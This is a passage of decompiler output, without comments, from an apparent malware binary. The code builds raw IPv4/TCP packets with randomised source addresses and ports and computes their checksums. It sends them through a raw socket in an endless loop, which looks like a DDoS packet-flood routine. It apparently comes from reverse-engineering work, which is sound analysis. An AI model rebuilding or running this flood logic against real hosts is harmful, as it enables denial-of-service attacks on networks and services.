                if ((local_138 & 0x1200) == 0x1200) {
                  puVar31 = (uint *)(iVar23 + iVar38 * 0x2010);
                  *puVar31 = local_4c;
                  *(short *)((int)puVar31 + 6) = local_144;
                  *(undefined2 *)(puVar31 + 1) = local_142;
                  puVar31[2] = local_13c;
                  iVar7 = FUN_0005dbe0(local_140);
                  uVar9 = FUN_0005db08(iVar7 + 1);
                  puVar31[3] = uVar9;
                  FUN_00061b28((int)puVar31 + iVar38 + 0x10,0,0x5e6);
                  *(undefined2 *)(puVar31 + 4) = 0x45;
                  *(undefined4 *)((int)puVar31 + 0x16) = 0x6400000;
                  uVar10 = FUN_00052090();
                  puVar31[7] = uVar10;
                  uVar10 = puVar31[0xc];
                  puVar31[10] = uVar30;
                  puVar31[0xb] = uVar9;
                  *(short *)((int)puVar31 + 0x26) = sVar4;
                  *(undefined2 *)(puVar31 + 9) = uVar5;
                  puVar31[8] = uVar32;
                  if (bVar42) {
                    uVar26 = DAT_000872cc ^ DAT_000872bc;
                    uVar32 = DAT_000872c8 ^ DAT_000872b8;
                    DAT_000872c8 = uVar32 ^ DAT_000872c0 << 0x11;
                    uVar9 = DAT_000872c0 ^ DAT_000872d0;
                    sVar4 = (short)DAT_000872d0 + (short)DAT_000872b8;
                    uVar30 = DAT_000872c4 ^ DAT_000872d4;
                    DAT_000872bc = uVar30 ^ DAT_000872bc;
                    DAT_000872d0 = uVar30 << 0xd | uVar9 >> 0x13;
                    DAT_000872d4 = uVar9 << 0xd | uVar30 >> 0x13;
                    DAT_000872cc = uVar26 ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
                    DAT_000872b8 = uVar9 ^ DAT_000872b8;
                    DAT_000872c0 = uVar32 ^ DAT_000872c0;
                    DAT_000872c4 = uVar26 ^ DAT_000872c4;
                  }
                  else {
                    uVar30 = FUN_0005dbe8(local_136);
                    sVar4 = FUN_0005db10(uVar30 >> 7);
                  }
                  *(ushort *)(puVar31 + 0xc) = (ushort)uVar10 & 0xe70f | 0x1850;
                  *(short *)((int)puVar31 + 0x32) = sVar4;
                  goto LAB_0003f718;
                }
                if ((local_138 & 0x500) != 0) break;
              }
              uVar45 = FUN_00063720();
              iVar8 = (int)((ulonglong)uVar45 >> 0x20) -
                      ((int)((ulonglong)uVar44 >> 0x20) + (uint)((uint)uVar45 < (uint)uVar44));
              bVar41 = 5 < (uint)uVar45 - (uint)uVar44;
            } while (0 < (int)(iVar8 + (uint)bVar41) == SBORROW4(-iVar8,(uint)bVar41));
            FUN_00063784(iVar7);
          }
LAB_0003f718:
          iVar7 = *(int *)(param_1 + 0xc);
          iVar38 = iVar38 + 1;
        } while (iVar38 < iVar7);
      }
      if (local_17c == 0) {
        local_188 = uVar35;
      }
      local_188 = local_188 & 0xffff;
      uVar35 = local_1a4;
      if (local_190 == 0) {
        uVar35 = local_188;
      }
      if (local_1a4 == 0) {
        uVar35 = local_188;
      }
      local_194 = 0;
      do {
        if (0 < iVar7) {
          iVar7 = 0;
          puVar24 = (undefined8 *)(iVar23 + 0x24);
          do {
            if (iVar23 != 0) {
              iVar38 = *(int *)(param_1 + 0x14);
              if (!bVar40) {
                if (local_17c == 0) {
                  uVar30 = uVar35;
                  if (local_1a4 != 0 && local_1a4 < local_190) {
                    uVar32 = DAT_000872c8 ^ DAT_000872b8;
                    DAT_000872c8 = uVar32 ^ DAT_000872c0 << 0x11;
                    uVar10 = DAT_000872c0 ^ DAT_000872d0;
                    uVar9 = DAT_000872cc ^ DAT_000872bc;
                    uVar30 = DAT_000872c4 ^ DAT_000872d4;
                    DAT_000872cc = uVar9 ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
                    bVar42 = CARRY4(DAT_000872d0,DAT_000872b8);
                    iVar8 = DAT_000872d0 + DAT_000872b8;
                    iVar22 = DAT_000872d4 + DAT_000872bc;
                    DAT_000872b8 = uVar10 ^ DAT_000872b8;
                    DAT_000872bc = uVar30 ^ DAT_000872bc;
                    DAT_000872c0 = uVar32 ^ DAT_000872c0;
                    DAT_000872c4 = uVar9 ^ DAT_000872c4;
                    DAT_000872d0 = uVar30 << 0xd | uVar10 >> 0x13;
                    DAT_000872d4 = uVar10 << 0xd | uVar30 >> 0x13;
                    FUN_00037550(iVar8,iVar22 + (uint)bVar42,(local_190 - local_1a4) + 1,
                                 (uint)(0xfffffffe < local_190 - local_1a4) -
                                 (uint)(local_190 < local_1a4));
                    uVar30 = extraout_r2_00 + local_1a4;
                  }
                  local_2c[0] = uVar30;
                  iVar22 = thunk_FUN_0005c234(uVar30);
                  if (iVar22 == 0) goto LAB_0003fc20;
                  uVar32 = 0;
                  if (uVar30 < 8) {
                    uVar10 = DAT_000872b8;
                    if (uVar30 != 0) {
LAB_0003fcc4:
                      uVar9 = DAT_000872c8 ^ uVar10;
                      uVar29 = DAT_000872c0 ^ DAT_000872d0;
                      uVar26 = DAT_000872cc ^ DAT_000872bc;
                      DAT_000872c8 = uVar9 ^ DAT_000872c0 << 0x11;
                      uVar39 = DAT_000872c4 ^ DAT_000872d4;
                      DAT_000872cc = uVar26 ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
                      DAT_000872b8 = uVar29 ^ uVar10;
                      local_158 = DAT_000872d0 + uVar10;
                      local_154 = DAT_000872d4 + DAT_000872bc + (uint)CARRY4(DAT_000872d0,uVar10);
                      DAT_000872bc = uVar39 ^ DAT_000872bc;
                      DAT_000872c0 = uVar9 ^ DAT_000872c0;
                      DAT_000872c4 = uVar26 ^ DAT_000872c4;
                      DAT_000872d0 = uVar39 << 0xd | uVar29 >> 0x13;
                      DAT_000872d4 = uVar29 << 0xd | uVar39 >> 0x13;
                      FUN_00036ff0(iVar22 + uVar32,&local_158,uVar30 - uVar32);
                    }
                  }
                  else {
                    do {
                      uVar9 = DAT_000872cc ^ DAT_000872bc;
                      uVar26 = DAT_000872c4 ^ DAT_000872d4;
                      *(int *)(iVar22 + uVar32) = DAT_000872d0 + DAT_000872b8;
                      iVar8 = DAT_000872d4 + DAT_000872bc;
                      DAT_000872bc = uVar26 ^ DAT_000872bc;
                      ((int *)(iVar22 + uVar32))[1] =
                           iVar8 + (uint)CARRY4(DAT_000872d0,DAT_000872b8);
                      uVar10 = DAT_000872c4 << 0x11;
                      DAT_000872c4 = uVar9 ^ DAT_000872c4;
                      DAT_000872cc = uVar9 ^ (uVar10 | DAT_000872c0 >> 0xf);
                      uVar10 = DAT_000872c0 ^ DAT_000872d0;
                      DAT_000872d4 = uVar10 << 0xd | uVar26 >> 0x13;
                      DAT_000872d0 = uVar26 << 0xd | uVar10 >> 0x13;
                      uVar10 = uVar10 ^ DAT_000872b8;
                      uVar9 = DAT_000872c8 ^ DAT_000872b8;
                      DAT_000872c8 = uVar9 ^ DAT_000872c0 << 0x11;
                      DAT_000872c0 = uVar9 ^ DAT_000872c0;
                      uVar9 = uVar32 + 0x10;
                      uVar32 = uVar32 + 8;
                      DAT_000872b8 = uVar10;
                    } while (uVar9 <= uVar30);
                    if (uVar32 < uVar30) goto LAB_0003fcc4;
                  }
                }
                else {
                  local_2c[0] = local_188;
                  iVar22 = thunk_FUN_0005c234(local_188);
                  if (iVar22 == 0) {
LAB_0003fc20:
                    iVar22 = 0;
                  }
                  else {
                    FUN_00036ff0(iVar22,local_17c,local_188);
                  }
                }
              }
              iVar8 = iVar23 + iVar7 * 0x2010;
              FUN_00036ff0(iVar8 + 0x38,iVar22,local_2c[0]);
              if (bVar1) {
                uVar30 = DAT_000872d4 + DAT_000872bc + (uint)CARRY4(DAT_000872d0,DAT_000872b8);
                uVar32 = DAT_000872d0 + DAT_000872b8 >> 2 | uVar30 * 0x40000000;
                uVar30 = uVar30 >> 2;
                uVar30 = uVar32 + uVar30 + (uint)CARRY4(uVar32,uVar30);
                uVar32 = DAT_000872cc ^ DAT_000872bc;
                uVar10 = DAT_000872c4 ^ DAT_000872d4;
                *(undefined *)(iVar8 + 0x18) =
                     (&DAT_000155bc)
                     [DAT_000872d0 + DAT_000872b8 & 3 |
                      (uVar30 - (((uint)((ulonglong)uVar30 * 0xaaaaaaab >> 0x20) & 0xfffffffe) +
                                uVar30 / 3)) * 4];
                uVar30 = DAT_000872c4 << 0x11;
                DAT_000872c4 = uVar32 ^ DAT_000872c4;
                DAT_000872bc = uVar10 ^ DAT_000872bc;
                DAT_000872cc = uVar32 ^ (uVar30 | DAT_000872c0 >> 0xf);
                uVar32 = DAT_000872c0 ^ DAT_000872d0;
                uVar30 = DAT_000872c8 ^ DAT_000872b8;
                DAT_000872d4 = uVar32 << 0xd | uVar10 >> 0x13;
                DAT_000872c8 = uVar30 ^ DAT_000872c0 << 0x11;
                DAT_000872d0 = uVar10 << 0xd | uVar32 >> 0x13;
                DAT_000872c0 = uVar30 ^ DAT_000872c0;
                DAT_000872b8 = uVar32 ^ DAT_000872b8;
              }
              *(short *)(iVar8 + 0x14) = (short)DAT_000872d0 + (short)DAT_000872b8;
              uVar32 = DAT_000872c8 ^ DAT_000872b8;
              DAT_000872c8 = uVar32 ^ DAT_000872c0 << 0x11;
              uVar9 = DAT_000872c0 ^ DAT_000872d0;
              uVar10 = DAT_000872cc ^ DAT_000872bc;
              DAT_000872b8 = uVar9 ^ DAT_000872b8;
              DAT_000872cc = uVar10 ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
              uVar30 = DAT_000872c4 ^ DAT_000872d4;
              DAT_000872c4 = uVar10 ^ DAT_000872c4;
              DAT_000872d4 = uVar9 << 0xd | uVar30 >> 0x13;
              DAT_000872d0 = uVar30 << 0xd | uVar9 >> 0x13;
              DAT_000872bc = uVar30 ^ DAT_000872bc;
              DAT_000872c0 = uVar32 ^ DAT_000872c0;
              uVar5 = FUN_0005db10((local_2c[0] & 0xffff) + 0x28 & 0xffff);
              *(undefined2 *)(iVar8 + 0x12) = uVar5;
              puVar36 = (undefined4 *)(iVar8 + 8);
              *(undefined2 *)(iVar8 + 0x1a) = 0;
              *(undefined4 *)(iVar8 + 0x28) = *puVar36;
              iVar11 = FUN_0005dbe8(*(undefined2 *)(iVar8 + 0x10));
              iVar12 = FUN_0005dbe8(*(undefined2 *)(iVar8 + 0x12));
              iVar13 = FUN_0005dbe8(*(undefined2 *)(iVar8 + 0x14));
              iVar14 = FUN_0005dbe8(*(undefined2 *)(iVar8 + 0x16));
              iVar15 = FUN_0005dbe8(*(undefined2 *)(iVar8 + 0x18));
              iVar16 = FUN_0005dbe8(*(undefined2 *)(iVar8 + 0x1a));
              iVar17 = FUN_0005dbe8(*(undefined2 *)(iVar8 + 0x1c));
              iVar18 = FUN_0005dbe8(*(undefined2 *)(iVar8 + 0x1e));
              iVar19 = FUN_0005dbe8(*(undefined2 *)(iVar8 + 0x20));
              iVar20 = FUN_0005dbe8(*(undefined2 *)(iVar8 + 0x22));
              uVar30 = local_2c[0];
              uVar32 = iVar11 + iVar12 + iVar13 + iVar14 + iVar15 + iVar16 + iVar17 + iVar18 +
                       iVar19 + iVar20;
              if (0xffff < uVar32) {
                do {
                  uVar32 = (uVar32 >> 0x10) + (uVar32 & 0xffff);
                } while (uVar32 >> 0x10 != 0);
              }
              puVar27 = (ushort *)(iVar8 + 0x24);
              iVar12 = 0;
              uVar10 = local_2c[0] + 0x14;
              *(ushort *)(iVar8 + 0x1a) = ~(ushort)uVar32;
              *(undefined2 *)(iVar8 + 0x34) = 0;
              iVar11 = FUN_0005db10(uVar10 & 0xffff);
              uVar26 = *(uint *)(iVar8 + 0x1c);
              uVar9 = *(uint *)(iVar8 + 0x20);
              uVar32 = uVar10;
              if (1 < (int)uVar10) {
                uVar32 = uVar30 + 0x12;
                iVar12 = 0;
                puVar28 = puVar27;
                if (5 < uVar32) {
                  uVar39 = (uVar32 >> 1) + 1;
                  uVar29 = uVar39 & 0xfffffffc;
                  auVar43 = ZEXT816(0);
                  uVar10 = uVar10 + uVar29 * -2;
                  uVar32 = uVar29;
                  puVar34 = puVar24;
                  do {
                    uVar44 = *puVar34;
                    puVar34 = puVar34 + 1;
                    uVar32 = uVar32 - 4;
                    auVar43 = VectorAdd(auVar43,uVar44,2,1);
                  } while (uVar32 != 0);
                  uVar44 = VectorAdd(auVar43._0_8_,auVar43._8_8_,4);
                  puVar27 = puVar27 + uVar29;
                  iVar12 = (int)uVar44 + (int)((ulonglong)uVar44 >> 0x20);
                  puVar28 = puVar27;
                  uVar32 = uVar10;
                  if (uVar39 == uVar29) goto LAB_0004004c;
                }
                do {
                  puVar27 = puVar28 + 1;
                  iVar12 = iVar12 + (uint)*puVar28;
                  uVar32 = uVar10 - 2;
                  bVar42 = 3 < uVar10;
                  uVar10 = uVar32;
                  puVar28 = puVar27;
                } while (bVar42);
              }
LAB_0004004c:
              if (uVar32 == 1) {
                iVar12 = iVar12 + (uint)(byte)*puVar27;
              }
              iVar13 = FUN_0005db10(*(undefined1 *)(iVar8 + 0x19));
              uVar32 = iVar11 + (uVar26 >> 0x10) + (uVar26 & 0xffff) + (uVar9 >> 0x10) +
                       (uVar9 & 0xffff) + iVar12 + iVar13;
              if (0xffff < uVar32) {
                do {
                  uVar32 = (uVar32 >> 0x10) + (uVar32 & 0xffff);
                } while (uVar32 >> 0x10 != 0);
              }
              *(ushort *)(iVar8 + 0x34) = ~(ushort)uVar32;
              FUN_0005dc84(iVar6,(undefined2 *)(iVar8 + 0x10),uVar30 + 0x28,0x4000,
                           iVar38 + iVar7 * 0x18 + 8,0x10);
              iVar38 = FUN_0005dbe0(*puVar36);
              uVar21 = FUN_0005db08(local_2c[0] + iVar38);
              *puVar36 = uVar21;
              if (!bVar40) {
                thunk_FUN_0005b784(iVar22);
              }
            }
            puVar24 = puVar24 + 0x402;
            iVar7 = iVar7 + 1;
          } while (iVar7 < *(int *)(param_1 + 0xc));
        }
        if ((local_1b0 != 0) && (local_194 = local_194 + 1, (int)local_1b0 <= local_194)) {
          FUN_00063a4c(1);
          local_194 = 0;
        }
        if (local_1a0 != 0) {
          FUN_00063a98();
        }
        iVar7 = *(int *)(param_1 + 0xc);
      } while( true );
    }
  }
  FUN_0005b1f4(0);
  FUN_00060e90();
  software_interrupt(0);
  do {
    software_interrupt(0);
  } while( true );
}


// ---------------------------------------------------------
// Function: FUN_0004014c @ 0004014c
// ---------------------------------------------------------

void FUN_0004014c(int param_1)

{
  ushort uVar1;
  ushort uVar2;
  ushort uVar3;
  ushort uVar4;
  ushort uVar5;
  ushort uVar6;
  ushort uVar7;
  ushort uVar8;
  ushort uVar9;
  undefined2 uVar10;
  int iVar11;
  int iVar12;
  undefined2 *puVar13;
  uint uVar14;
  uint uVar15;
  int iVar16;
  int iVar17;
  int iVar18;
  int iVar19;
  int iVar20;
  int iVar21;
  int iVar22;
  int iVar23;
  int iVar24;
  int iVar25;
  int iVar26;
  int iVar27;
  int iVar28;
  int iVar29;
  undefined4 uVar30;
  char *pcVar31;
  uint uVar32;
  int extraout_r2;
  uint uVar33;
  uint uVar34;
  uint uVar35;
  uint uVar36;
  byte bVar37;
  char *pcVar38;
  int iVar39;
  uint uVar40;
  uint uVar41;
  uint *puVar42;
  uint uVar43;
  uint uVar44;
  uint uVar45;
  uint uVar46;
  uint uVar47;
  int iVar48;
  uint uVar49;
  uint uVar50;
  uint uVar51;
  uint uVar52;
  uint uVar53;
  uint local_78;
  uint local_74;
  uint local_44;
  uint local_40;
  uint local_3c;
  uint local_30;
  uint local_2c;
  undefined4 local_28;
  
  pcVar38 = *(char **)(param_1 + 0x18);
  if (pcVar38 == (char *)0x0) {
    iVar28 = 0;
    local_74 = 0;
    local_78 = 0;
    goto LAB_000402b0;
  }
  local_74 = 0;
  local_78 = 0;
  if (*(int *)(param_1 + 0x10) < 1) {
LAB_000401d0:
    local_74 = 0;
    iVar28 = *(int *)(param_1 + 0x10);
    if (iVar28 < 1) goto LAB_0004023c;
LAB_000401f8:
    iVar29 = 0;
    pcVar31 = pcVar38;
    do {
      if (*pcVar31 == '\x01') {
        if (*(undefined2 **)(pcVar38 + iVar29 * 0xc + 4) != (undefined2 *)0x0) {
          local_74 = FUN_0005dbe8(**(undefined2 **)(pcVar38 + iVar29 * 0xc + 4));
          goto LAB_0004023c;
        }
        break;
      }
      iVar29 = iVar29 + 1;
      pcVar31 = pcVar31 + 0xc;
    } while (iVar28 != iVar29);
    iVar28 = *(int *)(param_1 + 0x10);
    local_74 = 0;
  }
  else {
    iVar28 = 0;
    pcVar31 = pcVar38;
    do {
      if (*pcVar31 == '\0') {
        if (*(undefined2 **)(pcVar38 + iVar28 * 0xc + 4) != (undefined2 *)0x0) {
          local_78 = FUN_0005dbe8(**(undefined2 **)(pcVar38 + iVar28 * 0xc + 4));
          goto LAB_000401d0;
        }
        break;
      }
      iVar28 = iVar28 + 1;
      pcVar31 = pcVar31 + 0xc;
    } while (*(int *)(param_1 + 0x10) != iVar28);
    local_78 = 0;
    iVar28 = *(int *)(param_1 + 0x10);
    if (0 < iVar28) goto LAB_000401f8;
LAB_0004023c:
    iVar28 = *(int *)(param_1 + 0x10);
  }
  if (0 < iVar28) {
    iVar29 = 0;
    pcVar31 = pcVar38;
    do {
      if (*pcVar31 == '\t') {
        if (*(undefined4 **)(pcVar38 + iVar29 * 0xc + 4) != (undefined4 *)0x0) {
          iVar28 = FUN_0005dbe0(**(undefined4 **)(pcVar38 + iVar29 * 0xc + 4));
          goto LAB_000402b0;
        }
        break;
      }
      iVar29 = iVar29 + 1;
      pcVar31 = pcVar31 + 0xc;
    } while (iVar28 != iVar29);
  }
  iVar28 = 0;
LAB_000402b0:
  iVar29 = FUN_0005b388(*(undefined4 *)(param_1 + 0xc),4);
  if ((iVar29 != 0) && (iVar11 = FUN_0005ddb4(2,3,6), iVar11 != -1)) {
    local_28 = 1;
    iVar12 = FUN_0005dcb4(iVar11,0,3,&local_28,4);
    if (iVar12 != -1) {
      iVar12 = *(int *)(param_1 + 0xc);
      if (0 < iVar12) {
        iVar48 = 0;
        iVar39 = 0;
        do {
          iVar12 = *(int *)(param_1 + 0x14);
          puVar13 = (undefined2 *)FUN_0005b388(0x5e6,1);
          *(undefined2 **)(iVar29 + iVar39 * 4) = puVar13;
          FUN_00061b28(puVar13 + 5,0,0x5dc);
          uVar32 = DAT_000872b8;
          puVar13[2] = (short)DAT_000872d0 + (short)DAT_000872b8;
          uVar43 = DAT_000872c0 ^ DAT_000872d0;
          DAT_000872b8 = uVar43 ^ DAT_000872b8;
          puVar13[4] = 0x640;
          uVar40 = DAT_000872c4 ^ DAT_000872d4;
          *puVar13 = 0x45;
          uVar32 = DAT_000872c8 ^ uVar32;
          DAT_000872c8 = uVar32 ^ DAT_000872c0 << 0x11;
          uVar33 = DAT_000872cc ^ DAT_000872bc;
          DAT_000872d0 = uVar40 << 0xd | uVar43 >> 0x13;
          DAT_000872cc = uVar33 ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
          DAT_000872d4 = uVar43 << 0xd | uVar40 >> 0x13;
          DAT_000872bc = uVar40 ^ DAT_000872bc;
          DAT_000872c0 = uVar32 ^ DAT_000872c0;
          DAT_000872c4 = uVar33 ^ DAT_000872c4;
          uVar10 = FUN_0005db10(0x3c);
          puVar13[1] = uVar10;
          uVar10 = FUN_0005db10(0x4000);
          uVar30 = *(undefined4 *)(iVar12 + iVar48);
          puVar13[3] = uVar10;
          *(undefined4 *)(puVar13 + 8) = uVar30;
          uVar30 = FUN_00052090();
          uVar32 = DAT_000872c8;
          local_2c = DAT_000872c8;
          *(undefined4 *)(puVar13 + 6) = uVar30;
          if (local_74 == 0) {
            uVar43 = DAT_000872c0 ^ DAT_000872d0;
            local_30 = DAT_000872cc ^ DAT_000872bc ^ (DAT_000872c4 << 0x11 | DAT_000872c0 >> 0xf);
            uVar33 = DAT_000872c4 ^ DAT_000872d4;
            uVar40 = uVar33 ^ DAT_000872bc;
            uVar49 = uVar43 ^ DAT_000872b8;
            local_40 = uVar43 << 0xd | uVar33 >> 0x13;
            local_3c = uVar33 << 0xd | uVar43 >> 0x13;
            uVar43 = DAT_000872cc ^ DAT_000872bc ^ DAT_000872c4;
            uVar33 = DAT_000872d0 + DAT_000872b8 & 0xffff;
            local_2c = uVar32 ^ DAT_000872b8 ^ DAT_000872c0 << 0x11;
            uVar32 = uVar32 ^ DAT_000872b8 ^ DAT_000872c0;
          }
          else {
            local_30 = DAT_000872cc;
            local_3c = DAT_000872d0;
            uVar33 = local_74;
            uVar40 = DAT_000872bc;
            uVar43 = DAT_000872c4;
            uVar32 = DAT_000872c0;
            local_40 = DAT_000872d4;
            uVar49 = DAT_000872b8;
          }
          uVar10 = FUN_0005db10(uVar33);
          puVar13[10] = uVar10;
          if (local_78 == 0) {
            uVar15 = local_30 ^ uVar40;
            uVar47 = uVar32 ^ local_3c;
            local_30 = uVar15 ^ (uVar43 << 0x11 | uVar32 >> 0xf);
            uVar33 = uVar43 ^ local_40;
            uVar46 = uVar47 ^ uVar49;
            local_40 = uVar47 << 0xd | uVar33 >> 0x13;
            uVar40 = uVar33 ^ uVar40;
            local_44 = uVar33 << 0xd | uVar47 >> 0x13;
            uVar33 = local_2c ^ uVar49;
            uVar43 = uVar15 ^ uVar43;
            local_2c = uVar33 ^ uVar32 << 0x11;
            uVar32 = uVar33 ^ uVar32;
            uVar33 = local_3c + uVar49 & 0xffff;
          }
          else {
            local_44 = local_3c;
            uVar33 = local_78;
            uVar46 = uVar49;
          }
          uVar10 = FUN_0005db10(uVar33);
          DAT_000872c8 = local_2c ^ uVar46 ^ uVar32 << 0x11;
          puVar13[0xb] = uVar10;
          uVar33 = uVar32 ^ local_44;
          puVar13[0x11] = (short)local_44 + (short)uVar46;
          DAT_000872b8 = uVar33 ^ uVar46;
          *(undefined4 *)(puVar13 + 0xc) = 0;
          *(undefined4 *)(puVar13 + 0xe) = 0;
          puVar13[0x13] = 0;
          DAT_000872c4 = local_30 ^ uVar40 ^ uVar43;
          DAT_000872cc = local_30 ^ uVar40 ^ (uVar43 << 0x11 | uVar32 >> 0xf);
          uVar43 = uVar43 ^ local_40;
          DAT_000872bc = uVar43 ^ uVar40;
          DAT_000872d4 = uVar33 << 0xd | uVar43 >> 0x13;
          DAT_000872d0 = uVar43 << 0xd | uVar33 >> 0x13;
          iVar48 = iVar48 + 0x18;
          DAT_000872c0 = local_2c ^ uVar46 ^ uVar32;
          puVar13[0x10] = puVar13[0x10] & 0xffaf | 0x2a0;
          iVar39 = iVar39 + 1;
          iVar12 = *(int *)(param_1 + 0xc);
        } while (iVar39 < iVar12);
      }
      do {
        if (0 < iVar12) {
          iVar39 = FUN_0005db10(0x28);
          iVar48 = 0;
          do {
            puVar42 = (uint *)(*(int *)(param_1 + 0x14) + iVar48 * 0x18);
            if ((char)puVar42[1] == ' ') {
              uVar51 = *puVar42;
              uVar46 = DAT_000872c4;
              uVar15 = DAT_000872b8;
              uVar34 = DAT_000872d0;
              uVar49 = DAT_000872c0;
              uVar47 = DAT_000872bc;
              uVar32 = DAT_000872c8;
              uVar33 = DAT_000872cc;
              uVar14 = DAT_000872d4;
            }
            else {
              bVar37 = 0x20 - (char)puVar42[1];
              uVar34 = FUN_0005db08(-1 << (uint)bVar37);
              uVar47 = DAT_000872d4;
              uVar15 = DAT_000872d0;
              uVar46 = DAT_000872cc;
              uVar49 = DAT_000872c8;
              uVar43 = DAT_000872c4;
              uVar40 = DAT_000872c0;
              uVar33 = DAT_000872bc;
              uVar32 = DAT_000872b8;
              uVar14 = puVar42[3];
              uVar51 = FUN_0005db08(DAT_000872d0 + DAT_000872b8 & ~(-1 << (uint)bVar37));
              uVar51 = uVar51 | uVar14 & uVar34;
              uVar15 = uVar40 ^ uVar15;
              uVar47 = uVar43 ^ uVar47;
              puVar42[3] = uVar51;
              *puVar42 = uVar51;
              uVar14 = uVar15 << 0xd | uVar47 >> 0x13;
              uVar34 = uVar47 << 0xd | uVar15 >> 0x13;
              uVar46 = uVar46 ^ uVar33;
              uVar47 = uVar47 ^ uVar33;
              uVar33 = uVar46 ^ (uVar43 << 0x11 | uVar40 >> 0xf);
              uVar49 = uVar49 ^ uVar32;
              uVar15 = uVar15 ^ uVar32;
              uVar32 = uVar49 ^ uVar40 << 0x11;
              uVar46 = uVar46 ^ uVar43;
              uVar49 = uVar49 ^ uVar40;
            }
            puVar13 = *(undefined2 **)(iVar29 + iVar48 * 4);
            uVar14 = uVar46 ^ uVar14;
            puVar13[2] = (short)uVar34 + (short)uVar15;
            *(uint *)(puVar13 + 8) = uVar51;
            local_40 = uVar33 ^ uVar47 ^ (uVar46 << 0x11 | uVar49 >> 0xf);
            uVar34 = uVar49 ^ uVar34;
            local_3c = uVar34 << 0xd | uVar14 >> 0x13;
            uVar40 = uVar14 << 0xd | uVar34 >> 0x13;
            uVar34 = uVar34 ^ uVar15;
            uVar43 = uVar32 ^ uVar15 ^ uVar49 << 0x11;
            uVar49 = uVar32 ^ uVar15 ^ uVar49;
            uVar14 = uVar14 ^ uVar47;
            uVar46 = uVar33 ^ uVar47 ^ uVar46;
            uVar32 = local_74;
            if (local_74 == 0) {
              uVar15 = local_40 ^ uVar14;
              uVar47 = uVar49 ^ uVar40;
              local_40 = uVar15 ^ (uVar46 << 0x11 | uVar49 >> 0xf);
              uVar32 = uVar46 ^ local_3c;
              uVar14 = uVar32 ^ uVar14;
              local_3c = uVar47 << 0xd | uVar32 >> 0x13;
              uVar33 = uVar40 + uVar34;
              uVar40 = uVar32 << 0xd | uVar47 >> 0x13;
              uVar32 = uVar43 ^ uVar34;
              uVar43 = uVar32 ^ uVar49 << 0x11;
              uVar49 = uVar32 ^ uVar49;
              uVar46 = uVar15 ^ uVar46;
              uVar32 = uVar33 & 0xffff;
              uVar34 = uVar47 ^ uVar34;
            }
            iVar12 = FUN_0005db10(uVar32);
            puVar13[10] = (short)iVar12;
            if (local_78 == 0) {
              uVar32 = uVar49 ^ uVar40;
              uVar15 = local_40 ^ uVar14;
              local_40 = uVar15 ^ (uVar46 << 0x11 | uVar49 >> 0xf);
              uVar33 = uVar46 ^ local_3c;
              uVar46 = uVar15 ^ uVar46;
              uVar14 = uVar33 ^ uVar14;
              local_3c = uVar32 << 0xd | uVar33 >> 0x13;
              local_44 = uVar40 + uVar34;
              uVar40 = uVar33 << 0xd | uVar32 >> 0x13;
              uVar32 = uVar32 ^ uVar34;
              uVar34 = uVar43 ^ uVar34;
              local_44 = local_44 & 0xffff;
              uVar43 = uVar34 ^ uVar49 << 0x11;
              uVar49 = uVar34 ^ uVar49;
            }
            else {
              local_44 = local_78;
              uVar32 = uVar34;
            }
            uVar33 = uVar49 ^ uVar40;
            local_3c = uVar46 ^ local_3c;
            uVar35 = local_40 ^ uVar14 ^ uVar46;
            uVar34 = uVar35 ^ (uVar33 << 0xd | local_3c >> 0x13);
            uVar47 = local_3c << 0xd | uVar33 >> 0x13;
            uVar44 = uVar43 ^ uVar32 ^ uVar49;
            uVar36 = uVar44 ^ uVar47;
            uVar33 = uVar33 ^ uVar32;
            uVar45 = uVar36 << 0xd | uVar34 >> 0x13;
            uVar15 = uVar36 ^ uVar33;
            uVar41 = uVar34 << 0xd | uVar36 >> 0x13;
            uVar34 = uVar34 ^ local_3c ^ uVar14;
            FUN_00037550(uVar41 + uVar15,uVar45 + uVar34 + (uint)CARRY4(uVar41,uVar15),0xa1,0);
            iVar16 = FUN_0005db10(local_44);
            puVar13[0x14] = 0x402;
            uVar47 = uVar47 + uVar33;
            *(uint *)(puVar13 + 0xc) = uVar47 & 0xffff;
            puVar13[0x11] = (short)(uVar40 + uVar32);
            puVar13[0xb] = (short)iVar16;
            iVar17 = FUN_0005db10(extraout_r2 + 0x514U & 0xffff);
            puVar13[5] = 0;
            *(undefined4 *)(puVar13 + 0x1a) = 0;
            *(undefined4 *)(puVar13 + 0x1c) = 0x7030301;
            *(undefined4 *)(puVar13 + 0x16) = 0xa080204;
            uVar33 = uVar43 ^ uVar32 ^ uVar49 << 0x11 ^ uVar33;
            uVar36 = uVar33 ^ uVar44;
            uVar41 = uVar36 ^ uVar41;
            uVar43 = local_40 ^ uVar14 ^ (uVar46 << 0x11 | uVar49 >> 0xf) ^ local_3c ^ uVar14;
            uVar52 = uVar43 ^ uVar35;
            uVar45 = uVar52 ^ uVar45;
            uVar14 = uVar33 ^ uVar44 << 0x11 ^ uVar15;
            uVar53 = uVar45 << 0xd | uVar41 >> 0x13;
            uVar49 = uVar14 ^ uVar36;
            uVar50 = uVar49 ^ uVar53;
            uVar15 = uVar41 ^ uVar15;
            DAT_000872b8 = uVar50 ^ uVar15;
            uVar33 = uVar43 ^ (uVar35 << 0x11 | uVar44 >> 0xf) ^ uVar34;
            uVar46 = uVar33 ^ uVar52;
            uVar43 = uVar46 ^ (uVar41 << 0xd | uVar45 >> 0x13);
            DAT_000872bc = uVar43 ^ uVar45 ^ uVar34;
            uVar14 = uVar14 ^ uVar36 << 0x11 ^ uVar15;
            DAT_000872c8 = uVar14 ^ uVar49 << 0x11;
            uVar33 = uVar33 ^ (uVar52 << 0x11 | uVar36 >> 0xf) ^ uVar45 ^ uVar34;
            DAT_000872cc = uVar33 ^ (uVar46 << 0x11 | uVar49 >> 0xf);
            DAT_000872c4 = uVar33 ^ uVar46;
            DAT_000872d0 = uVar43 << 0xd | uVar50 >> 0x13;
            DAT_000872d4 = uVar50 << 0xd | uVar43 >> 0x13;
            DAT_000872c0 = uVar14 ^ uVar49;
            uVar53 = uVar53 + uVar15;
            puVar13[0x15] = (short)iVar17;
            *(uint *)(puVar13 + 0x18) = uVar53;
            iVar18 = FUN_0005dbe8(*puVar13);
            iVar19 = FUN_0005dbe8(puVar13[1]);
            iVar20 = FUN_0005dbe8(puVar13[2]);
            iVar21 = FUN_0005dbe8(puVar13[3]);
